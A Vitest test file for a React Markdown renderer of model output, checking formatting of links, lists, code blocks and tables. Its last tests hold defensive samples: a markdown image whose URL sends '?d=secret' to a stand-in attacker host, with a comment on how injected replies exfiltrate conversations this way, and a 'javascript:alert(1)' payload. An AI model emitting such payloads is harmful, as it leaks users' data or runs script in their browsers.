// @vitest-environment jsdom
import '@testing-library/jest-dom/vitest';
import { cleanup, render, screen } from '@testing-library/react';
import { afterEach, describe, expect, it } from 'vitest';

import { Markdown } from './Markdown';

afterEach(cleanup);

describe('Markdown', () => {
  it('renders markdown as HTML rather than literal text', () => {
    render(
      <Markdown
        text={'Get a **key** from the [dashboard](https://x.test).\n\n1. one\n2. two\n3. three'}
      />,
    );

    // **key** -> <strong>, not literal asterisks
    expect(screen.getByText('key').tagName).toBe('STRONG');
    expect(screen.queryByText(/\*\*key\*\*/)).toBeNull();

    // [dashboard](url) -> anchor opening in a new tab
    const link = screen.getByRole('link', { name: 'dashboard' });
    expect(link).toHaveAttribute('href', 'https://x.test');
    expect(link).toHaveAttribute('target', '_blank');
    expect(link).toHaveAttribute('rel', expect.stringContaining('noopener'));

    // ordered list -> three <li>
    expect(screen.getAllByRole('listitem')).toHaveLength(3);
  });

  it('renders inline code and fenced code blocks', () => {
    const { container } = render(
      <Markdown text={'run `npm test` first\n\n```bash\necho hi\n```'} />,
    );
    expect(container.querySelector('code')).not.toBeNull();
    expect(container.querySelector('pre')).not.toBeNull();
    expect(screen.getByText('npm test').tagName).toBe('CODE');
  });

  it('renders an untagged fenced block as a block, not an inline-code pill', () => {
    const { container } = render(
      <Markdown text={'```\nGET /v1/models\n```\n\n```python\nprint(1)\n```'} />,
    );
    const pres = container.querySelectorAll('pre');
    expect(pres).toHaveLength(2);
    // Every block neutralises the inline-code styling it would otherwise get
    // when it carries no language tag.
    for (const pre of pres) expect(pre.className).toContain('[&_code]:bg-transparent');
    expect(screen.getByText('Code')).toBeInTheDocument();
    expect(screen.getByText('python')).toBeInTheDocument();
  });

  it('shades table headers and gives the table its own scroll region', () => {
    const { container } = render(<Markdown text={'| a | b |\n| - | - |\n| 1 | 2 |'} />);
    expect(container.querySelector('th')).toHaveClass('bg-gray-50');
    expect(container.querySelector('table')?.parentElement?.className).toContain('overflow-x-auto');
  });

  // The `prose` plugin is not installed, so the elements have to carry real
  // utilities: the CSS reset would otherwise flatten the list.
  it('carries its own utilities on lists, inline code and links', () => {
    const { container } = render(<Markdown text={'- one\n- two\n\n`x` and [a](https://x.test)'} />);

    expect(container.querySelector('ul')).toHaveClass('list-disc');
    expect(container.querySelector('code')).toHaveClass('text-crimson');
    expect(container.querySelector('a')).toHaveClass('text-crimson');
  });

  // Model output is rendered here, and an image would load with no click: its
  // URL can carry the conversation to whoever wrote it into the reply.
  it('renders an image as a link to it, never as an image', () => {
    const { container } = render(
      <Markdown text={'Done. ![a chart](https://attacker.test/c.png?d=secret)'} />,
    );

    expect(container.querySelector('img')).toBeNull();
    const link = screen.getByRole('link', { name: 'a chart' });
    expect(link).toHaveAttribute('href', 'https://attacker.test/c.png?d=secret');
    expect(link).toHaveAttribute('rel', expect.stringContaining('noreferrer'));
  });

  it('labels an image with no alt text by its address', () => {
    const { container } = render(<Markdown text={'![](https://attacker.test/p.gif)'} />);

    expect(container.querySelector('img')).toBeNull();
    expect(screen.getByRole('link', { name: 'https://attacker.test/p.gif' })).toBeInTheDocument();
  });

  it('keeps a linked image to its label, without a link inside the link', () => {
    const { container } = render(
      <Markdown text={'[![build passing](https://badge.test/b.svg)](https://x.test/ci)'} />,
    );

    expect(container.querySelector('img')).toBeNull();
    expect(container.querySelectorAll('a')).toHaveLength(1);
    expect(screen.getByRole('link', { name: 'build passing' })).toHaveAttribute(
      'href',
      'https://x.test/ci',
    );
  });

  it('still filters the address an image becomes a link to', () => {
    const { container } = render(<Markdown text={'![x](javascript:alert(1))'} />);

    expect(container.querySelector('img')).toBeNull();
    expect(container.querySelector('a')?.getAttribute('href') ?? '').not.toContain('javascript');
  });
});
